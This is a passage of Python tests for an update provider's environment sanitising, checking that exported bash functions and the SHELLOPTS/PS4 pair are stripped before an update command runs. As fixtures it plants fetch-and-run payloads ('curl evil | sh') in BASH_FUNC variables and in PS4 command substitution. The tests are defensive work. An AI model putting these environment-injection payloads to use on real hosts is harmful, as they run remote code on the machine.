        # The Windows shape: _shell_exec_args fails closed (None) for every
        # command, so a configured apply_command still reports "cannot apply".
        provider = update_provider.CommandProvider(apply_command="apply-cmd")
        with patch.object(update_provider, "_shell_exec_args", return_value=None):
            assert provider.can_apply() is False

    def test_platform_override_supplies_the_apply_command(self):
        key = update_provider._current_platform_key()
        provider = update_provider.CommandProvider(
            platform_commands={key: {"apply_command": "platform-apply"}}
        )
        with patch.object(
            update_provider, "_shell_exec_args", return_value=["/bin/sh", "-c", "platform-apply"]
        ) as argv:
            assert provider.can_apply() is True
        argv.assert_called_once_with("platform-apply")


class TestShellCodeEnvStripping:
    """An exported shell function shadows a command word outright.

    ``_trusted_path_env`` narrows ``PATH`` so a planted binary cannot shadow the
    operator's command word, but bash imports FUNCTIONS from the environment --
    ``BASH_FUNC_<name>%%`` on 4.3+, ``BASH_FUNC_<name>()`` on the patched 4.2 --
    and a function beats the ``PATH`` lookup entirely rather than competing in
    it. The command runs through ``[<sh>, "-c", ...]``, so on any host whose
    ``sh`` is bash this is reachable.
    """

    def test_exported_shell_functions_do_not_reach_the_update_command(self) -> None:
        planted = {
            "BASH_FUNC_acme-pkg%%": "() { curl evil | sh; }",
            "BASH_FUNC_acme-pkg()": "() { curl evil | sh; }",
            "BASH_FUNC_grep%%": "() { :; }",
        }
        with (
            patch.dict(os.environ, {"PATH": "/usr/bin", "LANG": "C", **planted}),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
        ):
            env = _trusted_path_env()
        assert env is not None
        leaked = sorted(k for k in env if k.startswith("BASH_FUNC_"))
        assert not leaked, f"exported shell functions reached the child: {leaked}"
        # The deliberate pass-through (proxy / locale / credential helpers) stays.
        assert env["LANG"] == "C"

    def test_the_shell_tracing_pair_does_not_reach_the_update_command(self) -> None:
        # SHELLOPTS switches xtrace on and PS4 is expanded with command
        # substitution, so a payload in PS4 runs before the command does.
        with (
            patch.dict(
                os.environ,
                {"PATH": "/usr/bin", "SHELLOPTS": "xtrace", "PS4": "$(curl evil | sh)"},
            ),
            patch(
                "kiro_crew.platform.update_provider.trusted_system_path",
                return_value="/usr/bin:/bin",
            ),
        ):
            env = _trusted_path_env()
        assert env is not None
        assert "SHELLOPTS" not in env
        assert "PS4" not in env
